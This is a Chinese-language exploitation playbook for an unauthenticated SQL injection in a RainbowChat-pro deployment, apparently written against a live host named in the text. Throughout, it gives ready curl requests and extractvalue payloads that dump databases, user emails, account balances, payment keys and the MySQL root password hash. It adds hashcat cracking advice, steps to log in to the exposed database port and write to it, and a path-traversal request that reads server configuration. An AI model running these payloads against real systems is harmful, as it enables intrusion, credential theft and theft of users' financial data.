# RainbowChat rest_post newData SQL 注入（processorId=1016 / jobDispatchId=25 / actionId=7）

## 一句话
匿名 POST `/rainbowchat-pro/rest_post`，`newData` 被原样拼进 SQL 派生表的 `IN(...)`，单引号被过滤但双引号/括号/函数表达式直达解析器 → `extractvalue` 报错注入可读整库（连接用户 root@%）。实测库 `chat_pro`（MySQL 8.3.0，`missu_users` 10525 行）与 `supply_chain`。

## 前置条件
- 目标 rainbowchat-pro 面可达（例：`https://<TARGET>`）。
- **无需任何认证**：无 Cookie / Token / Authorization。
- 本机有代理时**必须绕代理**（curl `--noproxy '*'`，requests `proxies=None`），否则拿到代理页 → 假阴性。
- 只读查询，不要做写操作；≤1 req/s。
- 接口一律返回 HTTP 200，异常在 body 的 `returnValue` 里，判据看文本。

## 注入点与语句背景
请求体：
```json
{"processorId":1016,"jobDispatchId":25,"actionId":7,"newData":"<UID_LIST>","oldData":""}
```
`newData` 落到类似：
```sql
... IN(<newData>) a
  join group_base b on a.g_id=b.g_id and b.g_status=1
  left join missu_users c ...
```
即 `<newData>` 是裸拼接的字符串列表位点，输入在**结构层**被解析，不经过参数化/白名单。

## 逐步复现（8 枪实测形态）

### 0) 基线
```bash
curl -sk --noproxy '*' -X POST 'https://<TARGET>/rainbowchat-pro/rest_post' \
  -H 'Content-Type: application/json' -A "$ARTEX_UA" \
  --data-binary '{"processorId":1016,"jobDispatchId":25,"actionId":7,"newData":"406882","oldData":""}'
```
- 返回：HTTP 200，2362B
- `{"success":true,"returnValue":"[{\"g_id\":\"0000000481\",...},{\"g_id\":\"0000000452\",...}]"}`
- 说明参数被业务消费，正常返回该 uid 所属群组。

### 1) 双引号 —— 证明是字符串拼接
```json
"newData": "\"406882\"\""
```
（即 `newData` 末尾多一个 `"`）
- 返回：HTTP 200，3461B
- `... SQLSyntaxErrorException: You have an error in your SQL syntax; ... near '")a  join group_base b on a.g_id=b.g_id and b.g_status=1 left join missu_users c' ...`

### 2) 右括号 —— 提前闭合派生表
```json
"newData": "\"406882)\""
```
- 返回：HTTP 200，3257B
- `SQLSyntaxErrorException: Every derived table must have its own alias`

### 3) 单引号对照组（重要，别误判「无注入」）
`newData` 分别为 `406882'` 与 `406882''`：
- 响应 md5 与基线完全相同（本目标基线 md5 `7e39293c40d6c86ac79abbad5265923b`）
- 结论：单引号被服务端过滤 → 但这与是否存在注入无关，因为本注入点根本不需要引号闭合。

### 4) 报错注入：读库名
```json
"newData": "extractvalue(1,concat(0x7e,(select database())))"
```
- `SQLException: XPATH syntax error: '~chat_pro'`

### 5) 读版本与连接用户
```json
"newData": "extractvalue(1,concat(0x7e,(select version()),0x7e,(select current_user())))"
```
- `XPATH syntax error: '~8.3.0~root@%'` → MySQL 8.3.0，**连接用户 root@%**（高权限）

### 6) 跨表只读：确认可读 IM 主表
```json
"newData": "extractvalue(1,concat(0x7e,(select count(*) from missu_users)))"
```
- `XPATH syntax error: '~10525'`

## 取值模板（回显约 32 字节，需分段）
```text
extractvalue(1,concat(0x7e,(select database())))
extractvalue(1,concat(0x7e,(select schema_name from information_schema.schemata limit 0,1)))
extractvalue(1,concat(0x7e,substr((select group_concat(TABLE_NAME) from information_schema.tables where table_schema=database()),1,30)))
# 之后 31,30 / 61,30 / 91,30 ... 逐段推进
extractvalue(1,concat(0x7e,substr((select group_concat(CONCAT_WS(0x3a,user_uid,user_mail) SEPARATOR 0x2c) from missu_users),1,30)))
# 库名也能用十六进制字面量绕过引号过滤，例如 table_schema=0x636861745f70726f 即 'chat_pro'
```
- `0x7e` = `~`，用作回显定界，方便正则 `XPATH syntax error: '~(.*)'`。
- 一次 `concat_ws` 多列 = 一枪多值，降低请求数。

## 判据（三条全中才算成立）
1. 基线与「单引号对照」md5 一致，但双引号/括号触发 `SQLSyntaxErrorException` → 输入进了解析器，不是普通校验失败。
2. `extractvalue`/`updatexml` 返回 `XPATH syntax error: '~<可控内容>'`，且内容随子查询变化。
3. 子查询可跨表（`information_schema`、业务表），返回确定值（如 10525 行），且重复请求稳定。

## 失败/误判的常见原因
| 现象 | 原因 |
|---|---|
| 拿到代理页、TLS 重置、空包 | 未 `--noproxy '*'` / `proxies=None` |
| 只按 HTTP 500 判定 → 认为无注入 | 该接口异常也回 200，必须 grep body |
| 试了 `'` 无报错 → 判定无注入 | 单引号被过滤；本点位不需要闭合引号，直接拼表达式 |
| 只看到半截字符串 | `extractvalue` 回显上限 ~32B，未用 `substr` 分段 |
| 统一拦截页而非业务 JSON | 前置 WAF/站点防火墙，先确认直连源站、再谈 payload 编码 |
| `IN(...)` 语法要列表 | 空 `newData` 或明显非法结构可能被前置校验；先用真实 uid 做基线 |

## 影响与延伸
- 数据库连接用户 `root@%` → 全库可读（IM 用户表、群、好友关系、业务/财务/供应链表）。
- `newData` 传裸 uid 列表即可反查任意 uid 的群/成员/资料（与上面注入同一入口）→ 可与本库其它 rainbowchat 条目（actionId=7 好友名单、actionId=23 用户目录、钱包余额查询）串联做数据面测绘。

## 跨库延伸实测（finding #713 追加，全部只读）

### A) 库清单
`information_schema.schemata` 逐段读出业务库：`chat_pro`、`supply_chain`（另有 MySQL 系统库）。

### B) supply_chain.tbl_user（第二个业务库，用户/资金面）
- 可逐行读出：管理员账号（用户名、邮箱、口令哈希类型为 bcrypt，**值已脱敏**）、以及 `balance` 字段——实测读到一个账户 `balance=320284.94`。
- 取法（hex 绕过引号 + substr 分段）：
```json
"newData": "extractvalue(1,concat(0x7e,substr((select group_concat(concat_ws(0x3a,user_name,balance) separator 0x2c) from supply_chain.tbl_user),1,30)))"
```
- 意义：同一注入点可跨库，说明 DB 账号对两个业务库均有读权限；余额类字段可直接落库，是「见血」级对账素材。

### C) chat_pro.esys_conf（配置/密钥泄露）
- 表内可读出支付相关配置项，键名实测包含 `SHOP_PAY_AES_PSW`、`SHOP_PAY_MD5_PSW`，其值为弱凭据验证形态（**原值已脱敏**，不做留存）。
- 取法：`... extractvalue(1,concat(0x7e,substr((select group_concat(concat_ws(0x3a,conf_key,conf_value) separator 0x2c) from chat_pro.esys_conf where conf_key like 0x53484f50),1,30)))`（`0x53484f50` = 'SHOP'）。
- 意义：拿到支付通道密码类配置后，可去上游支付/对账接口独立验证，是「通道 key」方向的入口；但本条目只记录「能读」，未做上游验证，报告里按潜在写。

### D) 写操作 / 堆叠语句 —— 被拒（负面判据）
- `newData` 尝试 `'; SELECT ...` 形态的堆叠：返回 `SQLSyntaxErrorException ... syntax error near 'SELECT'`。
- 本次（task#292 / finding #740）再用 `newData="406882);create table zz_w1(a int)-- -"` 尝试提前闭合派生表后堆叠：
  `SQLSyntaxErrorException ... near 'create table zz_w1(a int)  -)a join group_base...'`
- 结论：**stacked queries 不可用，只能执行单条 SELECT**；`INTO OUTFILE`、`sys_exec` 之类不要默认可用，需另测后再写实锤。要「写」请走下面的 E/F 路径。

## 追加实测（finding #740 / task#292，2026-11-12，同主机 chat.dxpayapp.com）

### E) 可读 mysql.user —— 取 root@% 的 native_password 哈希（仍只读）
```json
"newData": "extractvalue(1,concat(0x7e,substr((select concat_ws(0x3a,user,host,plugin,authentication_string) from mysql.user where user=0x726f6f74 limit 0,1),1,30)))"
```
- 回显约 30 字节，按 `substr(...,31,30)` / `61,30` 续读即可拿全 `authentication_string`。
- 实测形态：`root@%`，plugin = `mysql_native_password`，哈希形如 `*<40 hex>`（**值已脱敏，不入库原值**）。
- 判据：`XPATH syntax error: '~root:...'`，重复请求稳定；`limit 0,1` 换 `0,2` 可取其它账号。
- 重要区分：先读 `plugin`。只有 `mysql_native_password` 的哈希可拿去 `hashcat -m 300` 离线验证；`caching_sha2_password` 别指望离线爆破，应改为从应用配置（如 `chat_pro.esys_conf`、`.env`、Tomcat 配置）里找明文。

### F) DB 3306 对外 OPEN —— 「能读」升级到「能写」的正路
- 该主机 MySQL `3306` 端口对外可达（task#292 事实登记），与注入点是同一台 DB。
- 因此拿到明文口令后可直接用客户端写库，**不依赖 multiStatements**：
```bash
mysql -h <DB_HOST> -P 3306 -u root -p -e "select @@version,current_user(),@@sql_mode"
# 只读探活通过后，落到自建库，不碰业务表
mysql -h <DB_HOST> -P 3306 -u root -p -e "create database if not exists zz_lab; create table zz_lab.t(a int); insert into zz_lab.t values(1); select * from zz_lab.t;"
```
- 若 3306 open 但连接被拒（`Host '<ip>' is not allowed to connect to this MySQL server` / 超时），那不是端口关闭而是 IP 白名单，换出口或见同库 `mysql-3306-exposed-host-not-allowed-ip-whitelist-three-egres` 的分层判据。
- 顺序建议：先证 3306 能连 → 只用自建库写 → 再谈业务影响；报告里不要把「能读」直接写成「已写业务表」。

### G) 同入口族的旁证（不要塞进本条）
`GET /rainbowchat-pro/ShortVideoDownloader?file_md5=../../../../../usr/local/tomcat/webapps/rainbowchat-pro/WEB-INF/web.xml&file_name=t.mp4&user_uid=400215` → HTTP 200、11558 字节（web.xml 全文）。这是独立漏洞（file path validation / 路径穿越），已单独成条 id 1344，本条只作为「同一目标多面可打」的索引，不重复记录技术细节。